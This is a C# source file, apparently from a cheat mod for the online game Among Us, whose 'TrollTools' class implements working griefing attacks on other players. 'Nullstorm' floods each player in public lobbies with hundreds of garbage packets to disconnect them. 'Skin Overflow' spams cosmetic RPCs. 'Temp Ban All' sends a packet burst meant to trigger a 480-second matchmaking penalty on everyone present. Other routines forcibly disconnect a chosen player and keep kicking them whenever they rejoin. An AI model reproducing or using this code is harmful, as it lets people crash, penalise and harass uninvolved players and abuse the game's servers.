using System;
using System.Collections.Generic;
using AmongUs.Data;
using AmongUs.Matchmaking;
using Hazel;
using HydraMenu.network;
using InnerNet;
using UnityEngine;
using HydraTools = HydraMenu.Utilities;

namespace HydralumMobile;

internal static class TrollTools
{
    private const string MissingCosmetic = "missing";

    // Skin Overflow.
    // One RPC every 0.12 seconds is much gentler than the original
    // six RPCs every 0.05 seconds.
    private const float OverflowDuration = 30f;
    private const float OverflowWaveInterval = 0.12f;
    private const int SkinRpcsPerWave = 1;

    private static readonly List<string> overflowSkins = new();

    private static bool skinOverflow;
    private static int overflowGameId;
    private static int overflowSkinIndex;
    private static float overflowEnds;
    private static float nextOverflowWave;

    // Nocturne Nullstorm packet format.
    private const byte UnicastId = 6;
    private const byte BodyId = 2;
    private const byte GarbageOp = 13;
    private const int PayloadLength = 1000;
    private const int BurstsPerTarget = 7;
    private const int PacketsPerBurst = 50;
    private const uint RussianFilter = 8u;

    // Send one packet at a time instead of sending 50 in one frame.
    // 350 packets per target are still sent in total.
    private const float StormPacketInterval = 0.04f;
    private const float StormTargetGap = 0.20f;

    private const int TotalStormPacketsPerTarget =
        BurstsPerTarget * PacketsPerBurst;

    private static readonly string StormPayload =
        new string('A', PayloadLength);

    private static bool nullstormArmed;
    private static float nextNullstormProbe;
    private static string nullstormReason;

    // Shared paced sender for Nullstorm and targeted lobby disconnects.
    private static readonly List<StormTarget> stormTargets = new();

    private static bool stormRunning;
    private static bool stormIsNullstorm;
    private static int stormGameId;
    private static int stormTargetIndex;

    // Packet index for the current target.
    private static int stormBurstIndex;

    private static float stormReadyAt;
    private static float nextStormBurst;

    private sealed class StormTarget
    {
        internal int OwnerId;
        internal uint NetId;
    }

    // Anti-Rejoin.
    private static bool antiRejoin;
    private static WatchedPlayer watched;
    private static float nextAntiRejoinScan;
    private static float nextAntiRejoinKick;

    private sealed class WatchedPlayer
    {
        internal int GameId;
        internal int ClientId;
        internal string Puid = "";
        internal string FriendCode = "";
        internal string LastName = "";
    }

    internal static bool AntiRejoin
    {
        get => antiRejoin;
        set
        {
            antiRejoin = value;
            nextAntiRejoinScan = 0f;
            nextAntiRejoinKick = 0f;

            if (!value)
                watched = null;
        }
    }

    internal static string SkinOverflowLabel
    {
        get
        {
            if (!skinOverflow)
                return "Skin Overflow";

            int remaining = Mathf.Max(
                0,
                Mathf.CeilToInt(overflowEnds - Time.unscaledTime)
            );

            return $"Skin Overflow — {remaining}s";
        }
    }

    internal static string NullstormLabel
    {
        get
        {
            if (stormRunning && stormIsNullstorm)
                return "Nullstorm — Sending";

            return nullstormArmed
                ? "Nullstorm — Armed"
                : "Nullstorm";
        }
    }

    internal static string WatchedStatus
    {
        get
        {
            if (watched == null)
            {
                return "Anti-Rejoin target: disconnect a player first.";
            }

            string identity;

            if (watched.Puid.Length > 0)
            {
                identity = "PUID";
            }
            else if (watched.FriendCode.Length > 0)
            {
                identity = "friend code";
            }
            else
            {
                identity =
                    "client ID fallback; no stable account identity was available";
            }

            return $"Anti-Rejoin target: {watched.LastName} ({identity}).";
        }
    }

    internal static void StartSkinOverflow()
    {
        AmongUsClient client = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;

        if (client == null ||
            !client.AmConnected ||
            me == null ||
            me.Data == null ||
            LobbyBehaviour.Instance == null)
        {
            Say("Join a lobby first.");
            return;
        }

        if (client.AmHost)
        {
            Say(
                "Skin Overflow is intended for someone else's lobby; " +
                "join as a non-host."
            );
            return;
        }

        if (stormRunning)
        {
            Say(
                "Wait for the current packet storm to finish " +
                "before starting Skin Overflow."
            );
            return;
        }

        CacheOverflowSkins();

        overflowGameId = client.GameId;
        overflowSkinIndex = 0;
        overflowEnds = Time.unscaledTime + OverflowDuration;
        nextOverflowWave = Time.unscaledTime;
        skinOverflow = true;

        Say(
            $"Skin Overflow started with {overflowSkins.Count} skin IDs " +
            "for up to 30 seconds."
        );
    }

    internal static void StopSkinOverflow()
    {
        skinOverflow = false;
        overflowEnds = 0f;
        nextOverflowWave = 0f;
    }

    private static void CacheOverflowSkins()
    {
        overflowSkins.Clear();

        HatManager manager = HatManager.Instance;

        if (manager != null && manager.allSkins != null)
        {
            for (int i = 0; i < manager.allSkins.Length; i++)
            {
                SkinData skin = manager.allSkins[i];

                if (skin == null || string.IsNullOrEmpty(skin.ProductId))
                    continue;

                overflowSkins.Add(skin.ProductId);
            }
        }

        if (overflowSkins.Count == 0)
            overflowSkins.Add(MissingCosmetic);
    }

    private static void TickSkinOverflow()
    {
        if (!skinOverflow)
            return;

        float now = Time.unscaledTime;
        AmongUsClient client = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;

        if (client == null ||
            !client.AmConnected ||
            client.GameId != overflowGameId ||
            me == null ||
            me.Data == null ||
            LobbyBehaviour.Instance == null ||
            now >= overflowEnds)
        {
            StopSkinOverflow();
            return;
        }

        if (now < nextOverflowWave)
            return;

        // Do not try to catch up with multiple waves after a slow frame.
        nextOverflowWave = now + OverflowWaveInterval;

        NetworkedPlayerInfo.PlayerOutfit outfit = me.CurrentOutfit;

        if (outfit == null)
        {
            StopSkinOverflow();
            return;
        }

        var batch = new BatchedMessage
        {
            skipLocalHandling = true
        };

        for (int i = 0; i < SkinRpcsPerWave; i++)
        {
            string skin = overflowSkins[overflowSkinIndex];

            overflowSkinIndex =
                (overflowSkinIndex + 1) % overflowSkins.Count;

            batch.QueueSetSkinStr(
                me,
                skin,
                ++outfit.SkinSequenceId
            );
        }

        batch.FinishBatch();
    }

    internal static void StartNullstorm()
    {
        nullstormArmed = true;
        nextNullstormProbe = 0f;

        if (LobbyBehaviour.Instance == null ||
            PlayerControl.LocalPlayer == null)
        {
            Say(
                "Nullstorm armed. Join a public lobby; " +
                "it will wait for the lobby, then fire."
            );
        }
        else
        {
            Say(
                "Nullstorm armed. It will check the lobby and " +
                "start after a 2-second safety delay."
            );
        }
    }

    internal static void StopNullstorm()
    {
        nullstormArmed = false;

        if (stormRunning && stormIsNullstorm)
            StopStorm();

        Say("Nullstorm disarmed.");
    }

    private static void QueueNullstorm(float now)
    {
        if (!nullstormArmed || stormRunning)
            return;

        AmongUsClient client = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;

        if (client == null ||
            me == null ||
            me.Data == null ||
            client.GameId == 0 ||
            LobbyBehaviour.Instance == null)
        {
            return;
        }

        if (NullstormReason != null)
            return;

        var targets = new List<StormTarget>();

        foreach (PlayerControl player in PlayerControl.AllPlayerControls)
        {
            if (player == null ||
                player.Data == null ||
                player.Data.Disconnected)
            {
                continue;
            }

            if (player.OwnerId == client.ClientId)
                continue;

            targets.Add(new StormTarget
            {
                OwnerId = player.OwnerId,
                NetId = player.NetId
            });
        }

        if (targets.Count == 0)
            return;

        BeginStorm(
            targets,
            client.GameId,
            true,
            now + 2f
        );

        Say(
            $"Nullstorm is starting against {targets.Count} player(s) " +
            "after the safety delay."
        );
    }

    private static void BeginLobbyStorm(PlayerControl player)
    {
        AmongUsClient client = AmongUsClient.Instance;

        var targets = new List<StormTarget>
        {
            new StormTarget
            {
                OwnerId = player.OwnerId,
                NetId = player.NetId
            }
        };

        BeginStorm(
            targets,
            client.GameId,
            false,
            Time.unscaledTime + 0.25f
        );
    }

    private static void BeginStorm(
        List<StormTarget> targets,
        int gameId,
        bool isNullstorm,
        float readyAt)
    {
        // Prevent Skin Overflow from multiplying the outgoing packet rate.
        StopSkinOverflow();

        stormTargets.Clear();
        stormTargets.AddRange(targets);

        stormGameId = gameId;
        stormIsNullstorm = isNullstorm;
        stormTargetIndex = 0;
        stormBurstIndex = 0;
        stormReadyAt = readyAt;
        nextStormBurst = readyAt;
        stormRunning = true;
    }

    private static void StopStorm()
    {
        stormRunning = false;
        stormIsNullstorm = false;
        stormGameId = 0;
        stormTargetIndex = 0;
        stormBurstIndex = 0;
        stormReadyAt = 0f;
        nextStormBurst = 0f;
        stormTargets.Clear();
    }

    private static void TickStorm()
    {
        if (!nullstormArmed && !stormRunning)
            return;

        float now = Time.unscaledTime;
        AmongUsClient client = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;

        if (client == null ||
            !client.AmConnected ||
            me == null ||
            me.Data == null ||
            LobbyBehaviour.Instance == null)
        {
            if (stormRunning)
            {
                if (stormIsNullstorm)
                    nullstormArmed = false;

                StopStorm();
            }

            return;
        }

        QueueNullstorm(now);

        if (!stormRunning)
            return;

        // Reset if the room changes while a storm is active.
        if (client.GameId != stormGameId)
        {
            StopStorm();
            return;
        }

        if (now < stormReadyAt || now < nextStormBurst)
            return;

        if (stormTargetIndex >= stormTargets.Count)
        {
            StopStorm();
            return;
        }

        StormTarget target = stormTargets[stormTargetIndex];

        // A paced storm can outlive a target. Do not continue sending
        // hundreds of packets to an owner/net ID that already left.
        if (!StormTargetStillPresent(target))
        {
            stormTargetIndex++;
            stormBurstIndex = 0;
            nextStormBurst = now + 0.10f;
            return;
        }

        SendNullstormPacket(
            client,
            target,
            stormBurstIndex
        );

        stormBurstIndex++;
        nextStormBurst = now + StormPacketInterval;

        if (stormBurstIndex < TotalStormPacketsPerTarget)
            return;

        // Current target finished.
        stormBurstIndex = 0;
        stormTargetIndex++;
        nextStormBurst = now + StormTargetGap;

        if (stormTargetIndex < stormTargets.Count)
            return;

        bool wasNullstorm = stormIsNullstorm;
        int hitCount = stormTargets.Count;

        if (wasNullstorm)
            nullstormArmed = false;

        StopStorm();

        Say(
            wasNullstorm
                ? $"Nullstorm finished sending up to 350 paced packets " +
                  $"to each of {hitCount} player(s)."
                : "Targeted lobby disconnect packets finished sending."
        );
    }

    private static bool StormTargetStillPresent(StormTarget target)
    {
        foreach (PlayerControl player in PlayerControl.AllPlayerControls)
        {
            if (player == null || player.Data == null)
                continue;

            if (player.Data.Disconnected)
                continue;

            if (player.OwnerId == target.OwnerId &&
                player.NetId == target.NetId)
            {
                return true;
            }
        }

        return false;
    }

    private static string NullstormReason
    {
        get
        {
            if (Time.unscaledTime >= nextNullstormProbe)
                ProbeNullstorm();

            return nullstormReason;
        }
    }

    private static void ProbeNullstorm()
    {
        nextNullstormProbe = Time.unscaledTime + 0.25f;

        if (GameRussian())
        {
            nullstormReason = "Russian game language";
            return;
        }

        if (FilterRussian())
        {
            nullstormReason = "Russian language filter";
            return;
        }

        InnerNetClient net = AmongUsClient.Instance;

        if (LobbyBehaviour.Instance != null &&
            net != null &&
            !net.IsGamePublic)
        {
            nullstormReason = "private lobby";
            return;
        }

        nullstormReason = null;
    }

    private static bool GameRussian()
    {
        if (DataManager.Settings == null ||
            DataManager.Settings.Language == null)
        {
            return false;
        }

        return DataManager.Settings.Language.CurrentLanguage ==
               SupportedLangs.Russian;
    }

    private static bool FilterRussian()
    {
        if (DataManager.Settings == null ||
            DataManager.Settings.Multiplayer == null)
        {
            return false;
        }

        return HasRussian(
                   DataManager.Settings.Multiplayer.ClassicFilterSet
               )
               || HasRussian(
                   DataManager.Settings.Multiplayer.HnSFilterSet
               );
    }

    private static bool HasRussian(GameFilterSet set)
    {
        if (set == null || set.Filters == null)
            return false;

        foreach (GameFilter filter in set.Filters)
        {
            if (filter == null || filter.Key != "Language")
                continue;

            ISubFilter sub = filter.SubFilter;

            if (sub == null)
                continue;

            LanguageFilter language = sub.TryCast<LanguageFilter>();

            return language != null &&
                   (language.AcceptedValues & RussianFilter) != 0;
        }

        return false;
    }

    private static void SendNullstormPacket(
        InnerNetClient net,
        StormTarget target,
        int sequence)
    {
        MessageWriter writer =
            MessageWriter.Get(SendOption.Reliable);

        try
        {
            writer.StartMessage(UnicastId);
            writer.Write(stormGameId);
            writer.WritePacked(target.OwnerId);

            writer.StartMessage(BodyId);
            writer.WritePacked(target.NetId);
            writer.Write(GarbageOp);

            // Reproduce the original 0–49 suffixes over seven bursts,
            // without allocating a new base payload every packet.
            writer.Write(
                StormPayload + (sequence % PacketsPerBurst)
            );

            writer.EndMessage();
            writer.EndMessage();

            net.SendOrDisconnect(writer);
        }
        finally
        {
            writer.Recycle();
        }
    }

    internal static void TempBanAll()
    {
        AmongUsClient client = AmongUsClient.Instance;
        PlayerControl me = PlayerControl.LocalPlayer;
        LobbyBehaviour lobby = LobbyBehaviour.Instance;

        if (client == null ||
            !client.AmConnected ||
            me == null ||
            lobby == null)
        {
            Say("Join a lobby first.");
            return;
        }

        if (!client.AmHost)
        {
            Say("Temp Ban All only works while you are the host.");
            return;
        }

        int otherPlayers = 0;

        foreach (PlayerControl player in PlayerTools.All())
        {
            if (!PlayerTools.Here(player) || player.AmOwner)
                continue;

            otherPlayers++;
        }

        if (otherPlayers == 0)
        {
            Say("There are no other players to penalize.");
            return;
        }

        int gameId = client.GameId;

        // Stop the other senders before running the supplied Ban480 routine.
        StopSkinOverflow();
        nullstormArmed = false;

        if (stormRunning)
            StopStorm();

        // This was part of the original supplied Ban480 routine.
        lobby.Despawn();

        // Message tag 2 is StartGame.
        // SendOption.Reliable has the same value as the original (SendOption)1.
        //
        // No KickPlayer calls are made. These packets attempt to cause the
        // matchmaking disconnect penalty, not an ordinary room/host ban.
        for (int i = 0; i < 98; i++)
        {
            MessageWriter writer =
                MessageWriter.Get(SendOption.Reliable);

            try
            {
                writer.StartMessage((byte)2);
                writer.Write(gameId);
                writer.EndMessage();

                ((InnerNetClient)client).SendOrDisconnect(writer);
            }
            finally
            {
                writer.Recycle();
            }
        }

        Say(
            $"Sent the 98-packet disconnect-penalty burst with " +
            $"{otherPlayers} other player(s) present. No host bans were issued. " +
            "The 480-second penalty depends on the current game/server version."
        );
    }

    internal static void DisconnectPlayer(PlayerControl player)
    {
        if (!PlayerTools.Here(player))
        {
            Say("That player has already left.");
            return;
        }

        if (player.AmOwner)
        {
            Say("Choose another player, not yourself.");
            return;
        }

        string name = PlayerTools.Name(player);

        if (!DisconnectNow(player, out string message))
        {
            Say(message);
            return;
        }

        Remember(
            player,
            AmongUsClient.Instance.GameId
        );

        nextAntiRejoinKick = Time.unscaledTime + 1.5f;
        nextAntiRejoinScan = 0f;

        Say($"{message} {name} is now remembered for Anti-Rejoin.");
    }

    private static bool DisconnectNow(
        PlayerControl player,
        out string message)
    {
        AmongUsClient client = AmongUsClient.Instance;

        if (client == null ||
            !client.AmConnected ||
            !PlayerTools.Here(player))
        {
            message = "Join a game with that player first.";
            return false;
        }

        if (client.AmHost)
        {
            PlayerTools.Kick(player);
            message = "Host kick sent.";
            return true;
        }

        if (ShipStatus.Instance == null)
        {
            if (LobbyBehaviour.Instance == null)
            {
                message =
                    "Join the lobby fully before using lobby disconnect.";

                return false;
            }

            if (stormRunning)
            {
                message =
                    "Another packet storm is running. " +
                    "Try again when it finishes.";

                return false;
            }

            // Avoid Viper's mixed host/owner RPCs, which could make
            // the server kick the local player instead.
            BeginLobbyStorm(player);

            message =
                "Targeted Nocturne-style lobby disconnect queued.";

            return true;
        }

        if (PlayerTools.IsHost(player))
        {
            message =
                "The in-game ventilation exploit cannot disconnect " +
                "the lobby host.";

            return false;
        }

        if (!HydraTools.IsAnticheatPresent())
        {
            message =
                "The in-game ventilation exploit only works in " +
                "server-authoritative lobbies.";

            return false;
        }

        PlayerTools.Kick(player);
        message = "Ventilation disconnect sent.";
        return true;
    }

    private static void Remember(
        PlayerControl player,
        int gameId)
    {
        watched = new WatchedPlayer
        {
            GameId = gameId,
            ClientId = player.Data.ClientId,
            Puid = player.Data.Puid ?? "",
            FriendCode = player.Data.FriendCode ?? "",
            LastName = PlayerTools.Name(player)
        };
    }

    private static bool IsWatched(PlayerControl player)
    {
        if (watched == null ||
            player == null ||
            player.Data == null)
        {
            return false;
        }

        if (watched.Puid.Length > 0)
        {
            string puid = player.Data.Puid ?? "";

            return puid.Length > 0 &&
                   string.Equals(
                       watched.Puid,
                       puid,
                       StringComparison.Ordinal
                   );
        }

        if (watched.FriendCode.Length > 0)
        {
            string friendCode = player.Data.FriendCode ?? "";

            return friendCode.Length > 0 &&
                   string.Equals(
                       watched.FriendCode,
                       friendCode,
                       StringComparison.OrdinalIgnoreCase
                   );
        }

        return player.Data.ClientId == watched.ClientId;
    }

    private static void TickAntiRejoin()
    {
        if (!antiRejoin || watched == null)
            return;

        float now = Time.unscaledTime;

        if (now < nextAntiRejoinScan)
            return;

        nextAntiRejoinScan = now + 0.25f;

        AmongUsClient client = AmongUsClient.Instance;

        if (client == null ||
            !client.AmConnected ||
            PlayerControl.LocalPlayer == null)
        {
            return;
        }

        if (client.GameId != watched.GameId)
        {
            watched = null;
            return;
        }

        if (now < nextAntiRejoinKick)
            return;

        foreach (PlayerControl player in PlayerTools.All())
        {
            if (!PlayerTools.Here(player) ||
                player.AmOwner ||
                !IsWatched(player))
            {
                continue;
            }

            if (DisconnectNow(player, out _))
            {
                watched.ClientId = player.Data.ClientId;
                watched.LastName = PlayerTools.Name(player);
                nextAntiRejoinKick = now + 1.5f;
            }

            break;
        }
    }

    internal static void Tick()
    {
        TickSkinOverflow();

        try
        {
            TickStorm();
        }
        catch (Exception ex)
        {
            nullstormArmed = false;
            StopStorm();

            Platform.LogError($"Troll packet storm: {ex}");

            Say(
                "The packet storm stopped after a network error. " +
                "Check the log."
            );
        }

        TickAntiRejoin();
    }

    private static void Say(string message)
        => MenuPlugin.Window.Say(message);
}
